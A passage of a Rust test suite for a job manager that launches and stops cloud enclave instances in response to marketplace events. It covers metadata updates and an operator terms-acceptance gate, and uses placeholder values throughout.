                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(400),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/updated-enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_debug_update_after_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"debug\":true}".to_string(),31000000000000u64,31000u64,0)),
            (400, Action::MetadataUpdated("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string())),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: true,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(400),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_other_metadata_update_after_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            // init params have also been updated in the metadata. should fail this job.
            (400, Action::MetadataUpdated("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/updated-enclave.eif\",\"instance\":\"c6a.large\",\"memory\":4096,\"vcpu\":2}".to_string())),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(400),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_init_params_update_after_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (400, Action::MetadataUpdated("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"init_params\":\"c29tZSBwYXJhbXM=\"}".to_string())),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(400),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: b"some params".to_vec().into_boxed_slice(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_metadata_update_event_with_no_updates_after_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (400, Action::MetadataUpdated("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string())),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(400),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    // ---------------------------------------------------------------------------------------
    // operator terms
    // ---------------------------------------------------------------------------------------

    mod terms {
        use std::sync::{Arc, Mutex};

        use tokio::time::{sleep, Duration, Instant};

        use super::{run_test_with_terms, JobManagerParams, TestResults};
        use crate::market::{self, JobResult};
        use crate::terms::tests::version;
        use crate::terms::{
            JobTermsState, JobTermsStatus, MemStore, Terms, TermsGate, TermsVersion,
        };
        use crate::test::{
            self, compute_address_word, compute_instance_id, Action, TestAwsOutcome,
        };

        fn owner() -> String {
            compute_address_word("owner")
        }

        fn job() -> String {
            format!("0x{:064x}", 1)
        }

        fn params() -> JobManagerParams {
            JobManagerParams {
                job_id: market::JobId {
                    id: job(),
                    operator: "abc".into(),
                    contract: "xyz".into(),
                    chain: "123".into(),
                },
                allowed_regions: vec!["ap-south-1".to_owned()],
                address_whitelist: vec![],
                address_blacklist: vec![],
            }
        }

        // funded for a long time
        fn open(terms: Option<&str>, timestamp: i64) -> Action {
            let terms = terms
                .map(|t| format!(",\"terms\":\"{t}\""))
                .unwrap_or_default();
            Action::Open(
                format!("{{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2{terms}}}"),
                31000000000000u64,
                31000000000u64,
                timestamp,
            )
        }

        fn spin_up(start: Instant, at: u64, counter: u64) -> TestAwsOutcome {
            TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                time: start + Duration::from_secs(at),
                job: job(),
                instance_type: "c6a.xlarge".into(),
                family: "salmon".into(),
                region: "ap-south-1".into(),
                req_mem: 4096,
                req_vcpu: 2,
                bandwidth: 76,
                image_url: "https://example.com/enclave.eif".into(),
                debug: false,
                init_params: [].into(),
                contract_address: "xyz".into(),
                chain_id: "123".into(),
                instance_id: compute_instance_id(counter),
            })
        }

        fn spin_down(start: Instant, at: u64) -> TestAwsOutcome {
            TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start + Duration::from_secs(at),
                job: job(),
                region: "ap-south-1".into(),
            })
        }

        fn v1() -> TermsVersion {
            version("1", 1, 0)
        }

        fn v2() -> TermsVersion {
            version("2", 2, 1000)
        }

        async fn new_terms(required_from: Option<u64>) -> Arc<Terms> {
            Arc::new(
                Terms::new(
                    None,
                    vec![v1(), v2()],
                    required_from,
                    42161,
                    crate::terms::tests::PROVIDER,
                    Box::new(MemStore::default()),
                    None,
                )
                .await
                .unwrap(),
            )
        }

        // record the job status at the given moments
        fn probe(
            terms: &Arc<Terms>,
            start: Instant,
            at: Vec<u64>,
        ) -> Arc<Mutex<Vec<Option<JobTermsStatus>>>> {
            let seen = Arc::new(Mutex::new(vec![]));
            let (terms, seen2) = (terms.clone(), seen.clone());
            tokio::spawn(async move {
                for moment in at {
                    sleep(start + Duration::from_secs(moment) - Instant::now()).await;
                    seen2.lock().unwrap().push(terms.job_status(&job()));
                }
            });
            seen
        }

        fn status_state(s: &Option<JobTermsStatus>) -> Option<JobTermsState> {
            s.as_ref().map(|s| s.state)
        }

        async fn run(
            start: Instant,
            logs: Vec<(u64, Action)>,
            replayed: usize,
            res: JobResult,
            outcomes: Vec<TestAwsOutcome>,
            terms: &Arc<Terms>,
        ) {
            run_test_with_terms(
                start,
                logs,
                replayed,
                params(),
                TestResults { res, outcomes },
                Some(terms.clone() as Arc<dyn TermsGate>),
            )
            .await;
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_opened_before_cutoff_exempt() {
            let start = Instant::now();
            let terms = new_terms(Some(10)).await;
            let seen = probe(&terms, start, vec![200, 1200]);
            run(
                start,
                vec![(0, open(None, 0)), (1500, Action::Close)],
                0,
                JobResult::Done,
                // not stopped when v2 takes effect either
                vec![spin_up(start, 300, 0), spin_down(start, 1500)],
                &terms,
            )
            .await;
            let seen = seen.lock().unwrap();
            assert_eq!(status_state(&seen[0]), Some(JobTermsState::Ok));
            assert_eq!(status_state(&seen[1]), Some(JobTermsState::Ok));
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_not_required_only_logged() {
            let start = Instant::now();
            let terms = new_terms(None).await;
            run(
                start,
                vec![(0, open(Some("0x1234"), 0)), (1500, Action::Close)],
                0,
                JobResult::Done,
                vec![spin_up(start, 300, 0), spin_down(start, 1500)],
                &terms,
            )
            .await;
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_missing_hash_refused() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            let seen = probe(&terms, start, vec![200]);
            run(
                start,
                vec![(0, open(None, 0)), (400, Action::Close)],
                0,
                JobResult::Done,
                // never launched, the stop at open covers instances from before a restart
                vec![spin_down(start, 0), spin_down(start, 400)],
                &terms,
            )
            .await;
            let seen = seen.lock().unwrap();
            assert_eq!(
                seen[0],
                Some(JobTermsStatus {
                    state: JobTermsState::RefusedTerms,
                    required: Some(v1().terms_ref()),
                    stopped_at: None,
                })
            );
            // gone once the job manager exits
            assert_eq!(terms.job_status(&job()), None);
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_wrong_hash_refused() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            let wrong = format!("0x{}", "ee".repeat(32));
            let seen = probe(&terms, start, vec![200]);
            run(
                start,
                vec![(0, open(Some(&wrong), 0)), (400, Action::Close)],
                0,
                JobResult::Done,
                vec![spin_down(start, 0), spin_down(start, 400)],
                &terms,
            )
            .await;
            assert_eq!(
                status_state(&seen.lock().unwrap()[0]),
                Some(JobTermsState::RefusedTerms)
            );
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_accepted_launches() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            let seen = probe(&terms, start, vec![350]);
            run(
                start,
                vec![(0, open(Some(&v1().sha256), 0)), (400, Action::Close)],
                0,
                JobResult::Done,
                vec![spin_up(start, 300, 0), spin_down(start, 400)],
                &terms,
            )
            .await;
            assert_eq!(
                status_state(&seen.lock().unwrap()[0]),
                Some(JobTermsState::Ok)
            );
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_unaccepted_launches_once_accepted() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            let seen = probe(&terms, start, vec![200]);
            let t = terms.clone();
            tokio::spawn(async move {
                sleep(start + Duration::from_secs(500) - Instant::now()).await;
                t.add_acceptance(&owner(), &v1(), 500);
            });
            run(
                start,
                vec![(0, open(Some(&v1().sha256), 0)), (800, Action::Close)],
                0,
                JobResult::Done,
                vec![
                    spin_down(start, 0),
                    spin_up(start, 500, 0),
                    spin_down(start, 800),
                ],
                &terms,
            )
            .await;
            assert_eq!(
                status_state(&seen.lock().unwrap()[0]),
                Some(JobTermsState::RefusedTerms)
            );
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_new_version_stops_and_acceptance_relaunches() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            let seen = probe(&terms, start, vec![1100, 1300]);
            let t = terms.clone();
            tokio::spawn(async move {
                sleep(start + Duration::from_secs(1200) - Instant::now()).await;
                t.add_acceptance(&owner(), &v2(), 1200);
            });
            run(
                start,
                vec![(0, open(Some(&v1().sha256), 0)), (1500, Action::Close)],
                0,
                JobResult::Done,
                vec![
                    spin_up(start, 300, 0),
                    // v2 takes effect, the job stays open
                    spin_down(start, 1000),
                    // fresh instance after acceptance
                    spin_up(start, 1200, 1),
                    spin_down(start, 1500),
                ],
                &terms,
            )
            .await;
            let seen = seen.lock().unwrap();
            assert_eq!(
                seen[0],
                Some(JobTermsStatus {
                    state: JobTermsState::StoppedTerms,
                    required: Some(v2().terms_ref()),
                    stopped_at: Some(1000),
                })
            );
            assert_eq!(status_state(&seen[1]), Some(JobTermsState::Ok));
        }

        // a wake-up for another reason just after the new version took effect, but before the
        // terms timer fired, must not drop the pending check
        #[tokio::test(start_paused = true)]
        async fn test_terms_due_version_is_kept_until_judged() {
            let start = Instant::now();
            let context = super::TestSystemContext { start };
            let regions = vec!["ap-south-1".to_owned()];
            let mut state = market::JobState::new(
                &context,
                market::JobId {
                    id: "0x01".into(),
                    operator: "abc".into(),
                    contract: "xyz".into(),
                    chain: "123".into(),
                },
                300,
                &regions,
            );
            let gate: Arc<dyn market::TermsGate> = new_terms(Some(0)).await;
            state.terms = Some(gate);

            tokio::time::advance(Duration::from_millis(500_400)).await;
            assert_eq!(
                state.terms_change_duration(),
                Some(Duration::from_secs(500))
            );

            // v2 took effect at 1000, the job wakes at 1000.2 before its timer
            tokio::time::advance(Duration::from_millis(499_800)).await;
            assert_eq!(state.terms_change_duration(), Some(Duration::ZERO));
        }

        #[tokio::test(start_paused = true)]
        async fn test_terms_new_version_accepted_early_keeps_running() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            terms.add_acceptance(&owner(), &v2(), 0);
            run(
                start,
                vec![(0, open(Some(&v1().sha256), 0)), (1500, Action::Close)],
                0,
                JobResult::Done,
                vec![spin_up(start, 300, 0), spin_down(start, 1500)],
                &terms,
            )
            .await;
        }

        // restart long after v2 took effect, the owner accepted both versions
        #[tokio::test(start_paused = true)]
        async fn test_terms_restart_does_not_restop() {
            let start = Instant::now();
            tokio::time::advance(Duration::from_secs(5000)).await;
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            terms.add_acceptance(&owner(), &v2(), 1100);
            run(
                start,
                vec![(5000, open(Some(&v1().sha256), 0)), (5400, Action::Close)],
                1,
                JobResult::Done,
                vec![spin_up(start, 5300, 0), spin_down(start, 5400)],
                &terms,
            )
            .await;
        }

        // restart long after v2 took effect, the owner only accepted v1
        #[tokio::test(start_paused = true)]
        async fn test_terms_restart_keeps_stopped() {
            let start = Instant::now();
            tokio::time::advance(Duration::from_secs(5000)).await;
            let terms = new_terms(Some(0)).await;
            terms.add_acceptance(&owner(), &v1(), 0);
            let seen = probe(&terms, start, vec![5100]);
            run(
                start,
                vec![(5000, open(Some(&v1().sha256), 0)), (5400, Action::Close)],
                1,
                JobResult::Done,
                vec![spin_down(start, 5000), spin_down(start, 5400)],
                &terms,
            )
            .await;
            assert_eq!(
                seen.lock().unwrap()[0],
                Some(JobTermsStatus {
                    state: JobTermsState::StoppedTerms,
                    required: Some(v2().terms_ref()),
                    stopped_at: Some(1000),
                })
            );
        }

        // a held job still ends when it runs out of funds
        #[tokio::test(start_paused = true)]
        async fn test_terms_held_job_insolvency() {
            let start = Instant::now();
            let terms = new_terms(Some(0)).await;
            run(
                start,
                vec![(
                    0,
                    Action::Open(
                        format!("{{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"terms\":\"{}\"}}", v1().sha256),
                        31000000000000u64,
                        31000u64,
                        0,
                    ),
                )],
                0,
                JobResult::Done,
                vec![spin_down(start, 0), spin_down(start, 700)],
                &terms,
            )
            .await;
        }
    }
}
